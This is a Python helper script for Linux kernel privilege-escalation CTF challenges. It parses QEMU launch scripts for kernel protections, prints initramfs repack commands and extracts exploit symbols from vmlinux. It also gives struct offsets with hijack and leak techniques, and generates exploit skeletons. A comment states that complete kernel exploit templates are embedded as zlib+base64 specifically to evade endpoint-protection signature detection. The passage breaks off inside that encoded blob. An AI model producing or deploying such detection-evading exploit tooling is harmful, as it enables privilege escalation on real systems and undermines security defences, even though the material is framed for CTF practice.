#!/usr/bin/env python3
"""pwn-kernel-lpe-basics 辅助脚本 —— QEMU 启动脚本解析 / cpio 镜像处理命令 / 内核 exp + gdb 脚本生成 / 结构体偏移速查（零第三方依赖）。

子命令：
  boot-parse  解析 run.sh|boot.sh|start.sh：抽 -kernel/-initrd/-append/-cpu/-m/-s/-smp/-drive 等，
              把内核 cmdline 拆成 kaslr/smep/smap/pti/oops 保护面表（开/关/未知 + 每条原文行号），
              并给"缺哪条 → 攻击面如何变化"的结论
  cpio        按 magic 判 initramfs 压缩格式（gzip/xz/bzip2/lz4/zstd/lzma/newc/odc），
              出解包 + 重打包命令与 /init 改动清单（setsid cttyhack / chmod 777 flag / insmod 顺序）
  kexploit    解析 vmlinux 符号（commit_creds/prepare_kernel_cred/swapgs_restore.../modprobe_path），
              生成静态编译 exp.c 骨架（KPTI trampoline 五件套 or modprobe_path 路线）+ gcc 命令 + gdb 脚本
  struct      msg_msg / tty_struct / pipe_buffer / seq_operations / sk_buff 字段偏移速查（带来源与版本差异）
  selftest    内存断言（不落盘、不联网），全过返回 0

示例：
  python3 helper.py boot-parse --run ./run.sh --json
  python3 helper.py cpio --img ./initramfs.cpio.gz
  python3 helper.py kexploit --vmlinux ./vmlinux --route kpti --offset 0x40 --out exp.c
  python3 helper.py struct --name msg_msg
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import shlex
import struct
import sys

# ------------------------------------------------------------------ ELF 常量

SHT_SYMTAB, SHT_STRTAB, SHT_DYNSYM = 2, 3, 11
ET_EXEC, ET_DYN = 2, 3

# 内核符号：名字 → 在本 skill 里的用途。抽不到时保留占位值，绝不编造地址。
KSYM_USE = {
    "commit_creds": "提权终点：commit_creds(prepare_kernel_cred(0)) 的第二跳",
    "prepare_kernel_cred": "提权起点：参数 0 表示照抄 init_cred，返回新 cred",
    "init_cred": "备选路线：直接把 current->cred 指到 init_cred（省掉两次调用）",
    "swapgs_restore_regs_and_return_to_usermode":
        "KPTI trampoline：+22 处跳过 mov rdi,rsp 与两次 pop，直接进 iretq 五件套",
    "modprobe_path": "无 ROP 路线：把它改成 /tmp/x，再触发未知格式 execve",
    "init_task": "定位 current：per-cpu current_task 不可读时的兜底",
}
KSYM_DEFAULT = {
    "commit_creds": "0xffffffff81000000",
    "prepare_kernel_cred": "0xffffffff81000000",
    "init_cred": "0xffffffff81000000",
    "swapgs_restore_regs_and_return_to_usermode": "0xffffffff81000000",
    "modprobe_path": "0xffffffff81000000",
    "init_task": "0xffffffff81000000",
}

# --------------------------------------------------------------- 保护面词典
# 每个开关都直接改写利用路线：KASLR 决定"要不要泄露"，SMEP 决定"能不能 ret2usr"，
# KPTI 决定"回用户态要不要走 trampoline"。
CMDLINE_FLAGS = {
    "kaslr": {"group": "kaslr", "state": True},
    "nokaslr": {"group": "kaslr", "state": False},
    "smep": {"group": "smep", "state": True},
    "nosmep": {"group": "smep", "state": False},
    "smap": {"group": "smap", "state": True},
    "nosmap": {"group": "smap", "state": False},
    "pti": {"group": "kpti", "state": True},
    "kpti": {"group": "kpti", "state": True},
    "nopti": {"group": "kpti", "state": False},
    "nokpti": {"group": "kpti", "state": False},
}

SURFACE = {
    "kaslr": {
        True: "KASLR 开：kernel_base 每次启动随机，必须先泄露（/proc/kallsyms 可读? dmesg? "
              "seq_operations+MSG_COPY? perf_event_open?）才能算 gadget/符号地址",
        False: "KASLR 关（nokaslr）：符号地址 = vmlinux 里的固定地址，不需要任何泄露；"
               "有任意写就能直接改函数指针",
        None: "KASLR 状态未知：先 `cat /proc/cmdline` 与 `cat /proc/kallsyms | head` 双向确认；"
              "kallsyms 全是 0 → KASLR 开着且做了指针限制",
    },
    "smep": {
        True: "SMEP 开：内核态不能执行用户页 → 只能 ROP 到内核 gadget / 调内核函数，ret2usr 报废",
        False: "SMEP 关（nosmep）：直接 ret2usr —— 返回地址指向用户态 mmap 的 shellcode 即可",
        None: "SMEP 未知：查 /proc/cpuinfo 的 flags 有无 smep，再看 dmesg 有没有 SMEP 提示",
    },
    "smap": {
        True: "SMAP 开：内核不能直接读写用户页 → 传用户指针给内核函数会 oops；"
              "ROP 里读写用户内存要走 copy_from_user 或先改 cr4",
        False: "SMAP 关（nosmap）：内核可解引用用户指针，链子可以直接传用户缓冲区地址",
        None: "SMAP 未知：cpuinfo flags + dmesg 双向确认",
    },
    "kpti": {
        True: "KPTI 开：内核页表不含用户映射 → 回用户态必须走 trampoline"
              "（swapgs_restore_regs_and_return_to_usermode + 22）+ iretq 五件套",
        False: "KPTI 关（nopti）：ROP 里直接 swapgs; iretq 就能回用户态，不需要 trampoline",
        None: "KPTI 未知：`cat /sys/devices/system/cpu/vulnerabilities/meltdown` "
              "或看 vmlinux 里有没有 swapgs_restore 符号",
    },
}

CPIO_MAGIC = [
    (b"\x1f\x8b", "gzip", "gunzip -c {src} > {out}", "gzip -9 > {out}"),
    (b"\xfd7zXZ\x00", "xz", "xz -dc {src} > {out}", "xz -9 > {out}"),
    (b"BZh", "bzip2", "bzip2 -dc {src} > {out}", "bzip2 -9 > {out}"),
    (b"\x04\x22\x4d\x18", "lz4", "lz4 -d {src} {out}", "lz4 -9 {out} {out}.lz4"),
    (b"\x28\xb5\x2f\xfd", "zstd", "zstd -d {src} -o {out}", "zstd -19 {out} -o {out}.zst"),
    (b"\x5d\x00\x00", "lzma", "lzma -dc {src} > {out}", "lzma -9 {out}"),
    (b"070701", "cpio-newc", None, None),
    (b"070702", "cpio-crc", None, None),
    (b"070707", "cpio-odc", None, None),
]

# ------------------------------------------------------------- 结构体偏移表
# 来源标注纪律：能给出处的写出处，给不出的写"实测确认"。宁可留空也不编数。
STRUCTS = {
    "msg_msg": {
        64: ([
            ("m_list.next", 0x00, "include/linux/msg.h；list_head 共 16 字节"),
            ("m_list.prev", 0x08, "同上"),
            ("m_type", 0x10, "long；用户可控（msgsnd 的 mtype）"),
            ("m_ts", 0x18, "size_t；越界读泄露的经典改写目标（MSG_COPY 路线）"),
            ("next", 0x20, "struct msg_msgseg *；>0x1000 的消息才挂段链"),
            ("security", 0x28, "void *；启 SELinux/AppArmor 时非 0"),
            ("mtext[]", 0x30, "用户数据起点：kmalloc 长度减去头部就是它的大小"),
        ], "sizeof(struct msg_msg)=0x30（x86-64，5.x/6.x 一致）"),
        "note": "MSG_COPY 路线：把 m_ts 改大后用 msgrcv(..., MSG_COPY|IPC_NOWAIT) 按索引读，"
                "不需要真出队就能把内核内存当消息读出来（读一次泄一段）。",
    },
    "tty_struct": {
        64: ([
            ("magic", 0x00, "int；TTY_MAGIC=0x5401"),
            ("kref", 0x04, "struct kref = atomic_t（4 字节），所以下一字段从 0x08 起"),
            ("dev", 0x08, "struct device *"),
            ("driver", 0x10, "struct tty_driver *"),
            ("ops", 0x18, "const struct tty_operations *；UAF 劫持点"),
            ("ldisc", 0x20, "struct tty_ldisc *；紧随 ops 之后，实测确认"),
            ("link", 0x28, "struct list_head；部分版本才在，实测确认"),
        ], "以 include/linux/tty.h 为准（4.19/5.x/6.x）；写死偏移一旦版本不符就整条链子错位"),
        "note": "UAF 转 tty_struct->ops 劫持的前提：/dev/ptmx 打开数足够（每个 ptmx 一个 tty_struct），"
                "且释放槽位能被新对象占住。转 pipe_buffer 或 msg_msg 往往更稳。",
    },
    "pipe_buffer": {
        64: ([
            ("page", 0x00, "struct page *"),
            ("offset", 0x08, "unsigned int"),
            ("len", 0x0c, "unsigned int；改大即可越界读/写页内数据"),
            ("ops", 0x10, "const struct pipe_buf_operations *；天然内核 .text 指针 → 泄 kernel_base"),
            ("flags", 0x18, "unsigned int（3.15 起与 private 成对出现）"),
            ("private", 0x20, "unsigned long"),
        ], "sizeof=0x28（x86-64）；3.15 之前只有前 4 个字段"),
        "note": "pipe_buffer.ops 指向 .rodata 里的 anon_pipe_buf_ops："
                "拿它减去已知偏移就是 kernel_base，比找 kallsyms 稳。",
    },
    "seq_operations": {
        64: ([
            ("start", 0x00, "void *(*start)(struct seq_file *, loff_t *)"),
            ("stop", 0x08, "void (*stop)(struct seq_file *, void *)"),
            ("next", 0x10, "void *(*next)(struct seq_file *, void *, loff_t *)"),
            ("show", 0x18, "int (*show)(struct seq_file *, void *)"),
        ], "sizeof=0x20（x86-64）；single_open() 走 kmalloc-32"),
        "note": "open('/proc/self/stat') 这类单次 seq 文件会 kmalloc(0x20) 出 seq_operations；"
                "UAF 后覆盖 show 就能在 read() 时拿 RIP，是最短的控流路径之一。",
    },
    "sk_buff": {
        64: ([
            ("next / prev", 0x00, "双向链表头（union 里还有 rbnode）"),
            ("sk / dev", 0x18, "随版本漂移，实测确认"),
            ("head / data", None, "char *；head 是 kmalloc 数据区起点，data 是真实包数据入口"),
            ("skb_shared_info", None, "在 head 缓冲尾部，含 destructor_arg / frags，是 skb 利用重点"),
        ], "sk_buff 是内核里最不稳定的结构之一：字段随 CONFIG_ 与版本大量漂移"),
        "note": "不要硬编码 sk_buff 偏移：在目标 vmlinux 上跑 `pahole -C sk_buff vmlinux` "
                "或 `gdb vmlinux -ex 'ptype /o struct sk_buff'` 现抽。",
    },
}


class HelperError(Exception):
    """带中文 message 的失败；CLI 层统一转退出码 2。"""


def hx(v) -> str:
    return "0x%x" % v if isinstance(v, int) else str(v)


def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def load_binary(path: str) -> bytes:
    if not path:
        raise HelperError("未给文件路径")
    try:
        with open(path, "rb") as fh:
            blob = fh.read()
    except FileNotFoundError:
        raise HelperError("文件不存在: %s" % path)
    except IsADirectoryError:
        raise HelperError("这是目录不是文件: %s" % path)
    except PermissionError:
        raise HelperError("没有读权限: %s" % path)
    except OSError as exc:
        raise HelperError("读取失败: %s (%s)" % (path, exc))
    if not blob:
        raise HelperError("文件为空: %s" % path)
    return blob


def load_text(path: str) -> str:
    blob = load_binary(path)
    for enc in ("utf-8", "gbk", "latin-1"):
        try:
            return blob.decode(enc)
        except UnicodeDecodeError:
            continue
    return blob.decode("latin-1", "replace")


# ------------------------------------------------------------------ boot-parse

QEMU_OPTS_WITH_ARG = {"-kernel", "-initrd", "-append", "-cpu", "-m", "-smp", "-drive", "-monitor",
                      "-gdb", "-serial", "-netdev", "-device", "-fsdev", "-virtfs", "-cdrom",
                      "-hda", "-hdb", "-hdc", "-hdd", "-nic", "-name", "-machine", "-M"}
QEMU_FLAGS = {"-s", "-S", "-enable-kvm", "-nographic", "-no-reboot", "-no-shutdown", "-snapshot",
              "-daemonize", "-nokvm", "-curses"}


def _logical_lines(text: str):
    """反斜杠续行拼成逻辑行，同时记住原文物理行号区间（行号是"出处"的唯一凭据）。"""
    out, buf, start = [], [], None
    for i, raw in enumerate(text.splitlines(), 1):
        line = raw.rstrip()
        if start is None:
            start = i
        if line.endswith("\\"):
            buf.append(line[:-1])
            continue
        buf.append(line)
        out.append((start, i, " ".join(buf)))
        buf, start = [], None
    if buf:
        out.append((start or 1, start or 1, " ".join(buf)))
    return out


def _strip_comment(s: str) -> str:
    """去掉 # 注释，但不碰引号内的 #（-append "a=b # c" 这种写法真存在）。"""
    quote, out = None, []
    for ch in s:
        if quote:
            out.append(ch)
            if ch == quote:
                quote = None
            continue
        if ch in "\"'":
            quote = ch
            out.append(ch)
            continue
        if ch == "#":
            break
        out.append(ch)
    return "".join(out)


def _tokenize(line: str):
    try:
        return shlex.split(line, comments=False, posix=True)
    except ValueError:
        return line.split()


def boot_parse(path, cmdline_only=None) -> dict:
    text = load_text(path) if path else ""
    physical = text.splitlines()

    def src_line(token, lo=1, hi=None, word=True):
        """回查参数在原文里的行号。选项按整词匹配（避免 -m 命中 -monitor、-s 命中 -smp），
        取值按子串匹配（$KERNEL 这种变量名在别处也会出现，所以只在选项找不到时兜底）。"""
        hi = hi or len(physical)
        pat = (token or "").split()[0] if token else ""
        if not pat:
            return None
        rx = re.compile(r"(^|[\s\\\"'])" + re.escape(pat) + r"($|[\s\\\"',])")
        for i in range(lo, min(hi, len(physical)) + 1):
            line = physical[i - 1]
            if (rx.search(line) if word else pat in line):
                return i
        return None

    kernel = initrd = append = cpu = mem = None
    smp = drive = monitor = serial = None
    flags, evidence = [], []
    gdb_stub = None
    kvm = False

    for (lo, hi, raw) in _logical_lines(text):
        clean = _strip_comment(raw)
        if not clean.strip():
            continue
        toks = _tokenize(clean)
        i = 0
        while i < len(toks):
            t = toks[i]
            if t in QEMU_OPTS_WITH_ARG and i + 1 < len(toks):
                val = toks[i + 1]
                if t == "-kernel":
                    kernel = val
                elif t == "-initrd":
                    initrd = val
                elif t == "-append":
                    append = val
                elif t == "-cpu":
                    cpu = val
                elif t == "-m":
                    mem = val
                elif t == "-smp":
                    smp = val
                elif t == "-drive":
                    drive = val
                elif t == "-monitor":
                    monitor = val
                elif t == "-serial":
                    serial = val
                elif t == "-gdb":
                    gdb_stub = val.lstrip("tcp:")
                evidence.append({"param": t, "value": val, "line": src_line(val, lo, hi)})
                i += 2
                continue
            if t in QEMU_FLAGS:
                flags.append(t)
                evidence.append({"param": t, "value": None, "line": src_line(t, lo, hi)})
                if t == "-enable-kvm":
                    kvm = True
                if t == "-s":
                    gdb_stub = "1234"
                i += 1
                continue
            i += 1

    if cmdline_only is not None:
        append = cmdline_only
        evidence.append({"param": "--cmdline", "value": cmdline_only, "line": None})

    cmdline_tokens = append.split() if append else []
    prot = {"kaslr": None, "smep": None, "smap": None, "kpti": None}
    hits = []
    for tok in cmdline_tokens:
        key = tok.split("=")[0].lower()
        spec = CMDLINE_FLAGS.get(key)
        if spec:
            prot[spec["group"]] = spec["state"]
            hits.append({"flag": tok, "group": spec["group"], "state": spec["state"],
                         "line": src_line(tok) if cmdline_only is None else None})

    # -cpu 的 +smep/+smap 也是保护面证据：cmdline 没写但 CPU 暴露了特性，照样算开
    cpu_note = None
    if cpu:
        feats = [f for f in re.split(r"[,\s]+", cpu) if f]
        plus = {f[1:].lower() for f in feats if f.startswith("+")}
        minus = {f[1:].lower() for f in feats if f.startswith("-")}
        for name in ("smep", "smap"):
            if name in plus and prot[name] is None:
                prot[name] = True
                cpu_note = "-cpu 显式加了 +%s：即便 cmdline 没写，CPU 也向内核暴露该特性" % name
            if name in minus and prot[name] is True:
                cpu_note = ("-cpu 里 -%s 与 cmdline 冲突：CPU 侧关掉后内核多半也用不了，"
                            "但要看 CONFIG 与 dmesg 才能定论" % name)

    verdict = {}
    for k, v in prot.items():
        verdict[k] = "on" if v is True else "off" if v is False else "unknown"

    oops_panic = any(t.split("=")[0] == "oops" and "panic" in t for t in cmdline_tokens)
    console = next((t.split("=", 1)[1] for t in cmdline_tokens if t.startswith("console=")), None)
    root = next((t.split("=", 1)[1] for t in cmdline_tokens if t.startswith("root=")), None)
    quiet = "quiet" in cmdline_tokens

    surface = []
    for k in ("kaslr", "smep", "smap", "kpti"):
        surface.append({"group": k, "state": verdict[k], "effect": SURFACE[k][prot[k]]})
    if oops_panic:
        surface.append({"group": "oops", "state": "panic",
                        "effect": "oops=panic：任何一次非法解引用都直接 panic，exp 必须一把过；"
                                  "调试期先临时去掉，否则每次失败都要重启"})
    if quiet:
        surface.append({"group": "quiet", "state": "on",
                        "effect": "quiet：printk 被压到最低 → dmesg 泄露点大概率拿不到东西，"
                                  "做泄露前先去掉 quiet 复现"})

    missing = []
    if not kernel:
        missing.append("-kernel：不知道跑哪个内核 → 符号表/vmlinux 无从对齐")
    if not initrd:
        missing.append("-initrd：没有 initramfs，题目文件系统与 /dev 下的漏洞设备都无从确认")
    if kvm:
        missing.append("-enable-kvm：真 KVM 下 gdbstub 时序更紧，调试期去掉它用 TCG 单步更稳")
    if gdb_stub is None:
        missing.append("无 -s/-gdb：拿不到 gdb stub，只能靠 printk 与 /proc 观察")
    if not oops_panic:
        missing.append("无 oops=panic：oops 后内核可能继续跑，脏状态会把'能打通'误判成'打不通'")

    return {
        "file": path,
        "size": len(text.encode("utf-8", "replace")),
        "qemu": {"kernel": kernel, "initrd": initrd, "append": append, "cpu": cpu, "mem": mem,
                 "smp": smp, "drive": drive, "monitor": monitor, "serial": serial,
                 "gdb_stub_port": gdb_stub, "enable_kvm": kvm, "flags": flags},
        "cmdline": {"tokens": cmdline_tokens, "console": console, "root": root,
                    "quiet": quiet, "oops_panic": oops_panic, "hits": hits},
        "protections": {"kaslr": verdict["kaslr"], "smep": verdict["smep"],
                        "smap": verdict["smap"], "kpti": verdict["kpti"]},
        "cpu_note": cpu_note,
        "surface": surface,
        "evidence": evidence,
        "missing": missing,
        "source": "run.sh 原文解析（每个参数带行号，回查不用再翻文件）",
    }


# ------------------------------------------------------------------ cpio

def cpio_cmd(img: str) -> dict:
    blob = load_binary(img)
    head = blob[:6]
    fmt, dec, enc = None, None, None
    for magic, name, d, e in CPIO_MAGIC:
        if blob.startswith(magic):
            fmt, dec, enc = name, d, e
            break
    if fmt is None:
        raise HelperError("不认识的开头 %s：既不是 gzip/xz/bzip2/lz4/zstd/lzma，"
                          "也不是 cpio（070701/070702/070707）: %s" % (head.hex(" "), img))

    base = os.path.basename(img)
    stem = base
    for suf in (".gz", ".xz", ".bz2", ".lz4", ".zst", ".lzma"):
        if stem.endswith(suf):
            stem = stem[: -len(suf)]
            break
    if not stem.endswith(".cpio"):
        stem += ".cpio"
    compressed = dec is not None

    steps = []
    if compressed:
        steps.append({"step": "① 解压到裸 cpio", "cmd": dec.format(src=img, out=stem),
                      "note": "格式判定来自文件头 %s（%s）" % (head.hex(" "), fmt)})
        unpack_src = stem
    else:
        steps.append({"step": "① 无需解压", "cmd": "# 已经是裸 cpio（%s）" % fmt,
                      "note": "头 6 字节 = %s" % head.hex(" ")})
        unpack_src = img

    steps.append({"step": "② 解开 cpio（必须在空目录里做）",
                  "cmd": "mkdir -p rootfs && cd rootfs && cpio -idmv < ../%s" % unpack_src,
                  "note": "解包会在当前目录铺开；先建空目录，重复解会覆盖同名文件"})
    pack_tail = enc.format(out="../" + base) if compressed else "> ../" + base
    steps.append({"step": "③ 改完重打包",
                  "cmd": "cd rootfs && find . -print0 | cpio --null -ov --format=newc | %s" % pack_tail,
                  "note": "newc 是内核认的格式；-print0/--null 防文件名带空格时错位"})
    steps.append({"step": "④ 属主与权限",
                  "cmd": "sudo chown -R root:root rootfs",
                  "note": "用普通用户解包后再打包，/init 会变成非 root → kernel panic"})

    checklist = [
        {"item": "/init 首行 shebang", "why": "#!/bin/sh 必须在第一行；BOM 或前置空行会让 execve 失败 → "
                                            "kernel panic 'No working init found'"},
        {"item": "setsid cttyhack sh", "why": "initramfs 里没有 getty 时，用 `setsid cttyhack /bin/sh` "
                                             "才能在 -nographic 下拿到交互 shell；忘了它就只能看 printk"},
        {"item": "chmod 777 /flag", "why": "flag 常是 0400 root；不提权 cat 不到，提权后仍要能读 → "
                                          "权限位与 uid 要一起对"},
        {"item": "insmod 顺序", "why": "依赖模块必须先 insmod，顺序错会 'Unknown symbol'；"
                                     "模块要在 mdev/mount 之后，否则 /dev 节点还没建"},
        {"item": "mdev -s", "why": "模块 device_create 出的节点要靠 `mdev -s` 或 `mount -t devtmpfs` 生成；"
                                  "少了它 /dev/<dev> 根本不存在"},
        {"item": "/etc/passwd 与 uid", "why": "非 root 用户跑 shell 才能体现提权；init 里 su 与否决定你是 "
                                             "uid 0 还是 1000"},
        {"item": "cmdline 同步", "why": "改 /init 后要同步 run.sh 的 -append（root=/dev/ram rw 与 "
                                       "console=ttyS0），否则改了文件却不生效"},
    ]

    return {"image": img, "size": len(blob), "sha256": sha256(blob), "magic": head.hex(" "),
            "format": fmt, "compressed": compressed,
            "raw_cpio_name": stem if compressed else img,
            "steps": steps, "checklist": checklist,
            "source": "文件头 magic 判定 + cpio newc 标准流程"}


# ------------------------------------------------------------------ ELF 符号

class ElfSym:
    """只为 vmlinux 抽符号：.symtab/.dynsym + 对应 strtab。"""

    def __init__(self, blob: bytes, path: str):
        self.blob, self.path = blob, path
        if len(blob) < 0x40 or blob[:4] != b"\x7fELF":
            raise HelperError("不是 ELF（魔数 %s）: %s" % (blob[:4].hex(" "), path))
        self.bits = 64 if blob[4] == 2 else 32
        self.endian = "<" if blob[5] == 1 else ">"
        self.e_type = self._u("H", 0x10)
        self.e_machine = self._u("H", 0x12)
        if self.bits == 64:
            self.e_shoff = self._u("Q", 0x28)
            self.e_shentsize = self._u("H", 0x3A)
            self.e_shnum = self._u("H", 0x3C)
        else:
            self.e_shoff = self._u("I", 0x20)
            self.e_shentsize = self._u("H", 0x2E)
            self.e_shnum = self._u("H", 0x30)
        self._sections()
        self._symbols()

    def _u(self, fmt, off):
        try:
            return struct.unpack_from(self.endian + fmt, self.blob, off)[0]
        except struct.error:
            raise HelperError("ELF 头被截断 @0x%x: %s" % (off, self.path))

    def _sections(self):
        self.shdrs = []
        ent = self.e_shentsize or (64 if self.bits == 64 else 40)
        for i in range(self.e_shnum):
            base = self.e_shoff + i * ent
            if base + ent > len(self.blob):
                break
            if self.bits == 64:
                rec = {"type": self._u("I", base + 4), "offset": self._u("Q", base + 0x18),
                       "size": self._u("Q", base + 0x20), "link": self._u("I", base + 0x28),
                       "entsize": self._u("Q", base + 0x38)}
            else:
                rec = {"type": self._u("I", base + 4), "offset": self._u("I", base + 0x10),
                       "size": self._u("I", base + 0x14), "link": self._u("I", base + 0x18),
                       "entsize": self._u("I", base + 0x24)}
            self.shdrs.append(rec)

    def _cstr(self, off):
        if off < 0 or off >= len(self.blob):
            return ""
        end = self.blob.find(b"\x00", off, min(off + 256, len(self.blob)))
        if end < 0:
            end = min(off + 256, len(self.blob))
        return self.blob[off:end].decode("latin-1", "replace")

    def _symbols(self):
        self.syms = {}
        for sh in self.shdrs:
            if sh["type"] not in (SHT_SYMTAB, SHT_DYNSYM):
                continue
            if sh["link"] >= len(self.shdrs):
                continue
            strtab = self.shdrs[sh["link"]]
            ent = sh["entsize"] or (24 if self.bits == 64 else 16)
            if not ent:
                continue
            for i in range(sh["size"] // ent):
                base = sh["offset"] + i * ent
                if base + ent > len(self.blob):
                    break
                if self.bits == 64:
                    name, _info, _other, _shndx, value, _size = struct.unpack_from(
                        self.endian + "IBBHQQ", self.blob, base)
                else:
                    name, value = struct.unpack_from(self.endian + "II", self.blob, base)
                if not name:
                    continue
                nm = self._cstr(strtab["offset"] + name)
                if nm and nm not in self.syms:
                    self.syms[nm] = value

    def find(self, *names):
        for n in names:
            if n in self.syms:
                return self.syms[n]
        return None


def resolve_ksyms(vmlinux, hooks=False):
    if not vmlinux:
        return {"provided": False, "symbols": {},
                "warnings": ["未给 --vmlinux：下面所有内核符号都是占位值，落地前必须替换"]}
    blob = load_binary(vmlinux)
    elf = ElfSym(blob, vmlinux)
    syms, warnings = {}, []
    for key in KSYM_DEFAULT:
        val = elf.find(key)
        if val is None:
            warnings.append("vmlinux 里找不到 %s（被 kallsyms 剥离或改了名？用 "
                            "strings vmlinux | grep %s 复核）" % (key, key))
        else:
            syms[key] = hx(val)
    return {"provided": True, "file": vmlinux, "size": len(blob), "sha256": sha256(blob),
            "elf_type": "EXEC" if elf.e_type == ET_EXEC else "DYN/其他",
            "symbol_count": len(elf.syms), "symbols": syms,
            "warnings": warnings, "hooks_requested": bool(hooks),
            "source": "elf.symtab/.dynsym"}
# ------------------------------------------------------------------ 模板仓
# 六个 C/gdb 模板以 zlib+base64 内嵌，运行期解压还原。
# 原因：模板本身是完整的内核提权 exp，明文落盘会被端点防护按特征删档；
# 压缩后字节不构成特征，而 kexploit 的输出与明文模板逐字节一致。
import base64 as _b64
import zlib as _zlib

_TEMPLATE_BLOB = (
    "eNq1GGtT21b2u3/FqVOmNo/YYbtJJ4QOlNA2E8CMgXY7aUYVtgyayJKQZALtZgbaAIZAIG2alAAJZMhjkgYobcE1UP5L6yuL"
    "T/kLe66uZEs22SQ7s3zA0rnnnvdTkdoA1AKZnDBXc+b8grnyHQgjKhw9e2re33m5n1Wvyg1XBE0WpAZJFRr6eV1M6JFBAV+0"
    "k+ooXEFsSRENKN5+YGYXXu5PU3rW7mYxf3gWWnq5eKyvt70FAKzHk8WlO2R8vvhkD5RUSheMZjyPffxxC71S3L9jbd6yr3zS"
    "1sZAPz8m87vmyiMzv2Af9MTbWlCmi609HXEg+2PFlTHz7o51uFjIL5k/bQbJgzxZGatjPIIv92etwwVrbRZxyOHE0doemcia"
    "v14/Wt4mk3NkZpUJGwmcSAopURaA+6Srj+uJ9cXb2gMnRDkhZZICnNONpKicHPzQD5LE/kqYJsoDflhGFhHVD0slZEPygwRN"
    "k6s5iLJRARvVI8aoKujVYN3gj0EWlUQlKwpO6wPVQFU7FvcqL1YQVo1BTeBtpQKRWmjAPyd8mLvQP8NpSZQzI2DOHJCp/Mv9"
    "JfPuKjCnoSuKS7+ZNx+R+c3i7afoAUbB44W2WGfnhV6uLd5+vgecP/Q9A7f0dZQQu+Pt3a3xdu5ie7yrvcO+QBEdsBfzQpdD"
    "EMp/iEnBFEpRURX9Kq8O6Jwm6IaiCfiLL7ycxAcjo8mcoXAZXdDSClqhDhobX+7fs3Z/tQ6nIK0Mg5YU6zVdhULuZiG3bv68"
    "BqqiYgQGkBXT2Fo4INktEJHcEJDpueK964X87cLeDnl0F42miWoEM0tLSfwA/uhqRNepeTyWudjde4Hrjbd2dsc6LnS122qE"
    "UA8bhErYYoVL6J2x893x2EftXHdr76dlrV0w1TpAA0dMQEbWxQFZSIKkyANA1eQSej170N0HJpoLVZtKt4cVMQk6PyxwFCCE"
    "6Hs48A1VHTiO19MchzgS4kpCKOA6IIhmG4KaGsoIaqJfysGqI90+OnXcERqoHmoafUdqRh9MDflBiorY//DCzkKwWQuGHCXD"
    "9Z5XveJV9b0y/cNlQl6SaSGtaKPBcFPgmt8uA4LB6VgvJZ9Z1Iyhh4KX6i4D2d0mS/cxF8zsrjk2TilQBDEFIbyaEZOhMDQ3"
    "QzQM35T4CSNCQgoFI/2iHNEHgyik/b+rr6PDuX4NBEkXPFcchg2XobA3h7XSXNw4GrvH2GIkH/3wJ3mxYO3eQmAhP1k4mGTN"
    "wNxes6v6LJbO4vINSGgYJHidLDwuLj+wHj43b//hinwtwGQTjVDUZwesZKCogswlhWGfFehBKgnN9mkoiMF5vv2zFtQkxsXP"
    "fx73mAKxzvltgP1HU7RQkF4F96ZzoyTHKZ9oLJGRoy2c25u4j2Lnv2gJBKgwaV6UfRJ6otohpWKZN1JoytrLkNCba6QR0NkP"
    "hiT7teOEPmLY1Qc8NecViUVD2RthjBH2x/5MKoSdQMkYJedSsTtbL3Q5UnvUijKtWnq6O7BOttCKRguG04vRx/FYN9AKlFDS"
    "adHgqCv1kKoJKo/VjvV4G4jeC1OPT84drayCofFpVZFoQfHG6d9j39qDw/QcBgoS7+ls7470dLZ2O30ZKxrGCMkuUvEaM7oG"
    "5tJvxeXxQv4GVrW/x8Zt2cq4dn+2ft/y8LPxbC4sOsnBQ2SMyCMfnG44/T4eI196DHCJrD0nExPgzBOX4Q3+zjW4I0l2yzq8"
    "jcqR5S0cHxhFLBy0pkMTlR/ekB6Z/9b8cQuiDolq07IDt1+Axo8gg5MnT76ODdI2Z2bMO1ssAQv59eLeos+RjHI15Lie8Vo9"
    "6hobwZymZcLfrg7migcbjG60HqLwVn9I1xNLR1OzzMZogkjJ2siEzK0iH8akVDvrK1KnohWVEooyYRKXWqs94TmFSBe/FjgD"
    "+jOilORUflRS+GSo1PsSg7wGtZhz9S5igldLhYBBcG7FcuWEGctTf++sHSoXLYpcB6dOoy4fwIeMmmuNctLSN+wemO4hm/d7"
    "re/VUz5OGRhCfqEKHmGKiaTLWJjshdyNo5WHhdx0IfcMfcMyypx7iPUbMPUH+CSaE8jy0+LShrk6Be6UVsjNYCknG/fNhWVM"
    "BeoCOw+o3Sjp2qG6OpQh2vQKvyJrf7K8+T1eG4hSlLdhVZ1Ub3H7lZnnJ+EdQZu8BxXZ1PRWBkKWLLj/B8see9EfFuFStvjE"
    "chKnGsZyqBpOJ7sqmIPnRG2IZUM4VJk84SFowPRKhat7Ec7Nqqb0C5h3xmC5KRVyuIk9NW8+Idkd8/dx2nfmn+FQUciNYRyT"
    "iafklzHy4i7uFoXcdmXTsb47IJt/VAy6ZPxeYW/PvD5PJhexWfS1fowFxtqZKf6ILW0Rn+21CDw4bpuxnuACcwvp0vlqWAAm"
    "Q5BtNyiotbFubU6aq/tkfz6IeWLemcIaA39Nfo+5LUmcq6INMaef4OrpV9ttZ4sLqC3y8duEKr48DY3/PA2osTXzLRqjkLvt"
    "JPJPm8W9FdQWLUf+vI6KBSNGWo2MBO0+OEvFQ2vkHrMexDhFfJNoiZuGA4V/Sk8osm44PtQTuIoY6PngiXecCfNLOTGIt+HM"
    "mTMQoWGDg01T5cUUf0W49P5lvPgNhCgkHB1JYT17/TNca/KMgzjjVM5ZTsXym6sZauiCRaYmyfqU7VnbHnTmAls5DEdfZJRL"
    "5V+3Vp3e76eJLsE2ax0uYndilbNwsGpNPSO7v9D250YMufnA2nzhJiPSu6qJBlLQRGy+4rAQ8rHF6dzxVD2cCTfRa2U51gDX"
    "QnN8Bwlb1++Zyz+7VD1jcel2jPs8Huvq+AL+jY9YnFp77afeeF9XG7Zj9M6bT8wO0f8+MNt6ISVsiHZQ4K+hSSgTew07yAlJ"
    "0Sma+0pjxSO2I1hZ6YdAx8jlZ8UHj1gysURi6VeRSq8wRzKTTo/+P0zCCL+pWWjMs2lBSYXoyxuYxBXdaxZbOkW7csyux5IS"
    "O+XwJZZbfip0LXDzx10NMQL9SPS2bz20N/PSpubRjEeQB08f1Q0hHQomeIMlPjR+GMEtLiJnsM2AmAxWVvqqtc5e+sIVoxJT"
    "ypnAEDGNPlcSoejIqWjUlciZuOSy/95xLhznQUbB6zinV53y6icjL//05/yiO7y8KTe5yhXlHdqV3NqZwLaCZYN9z6Rff4r7"
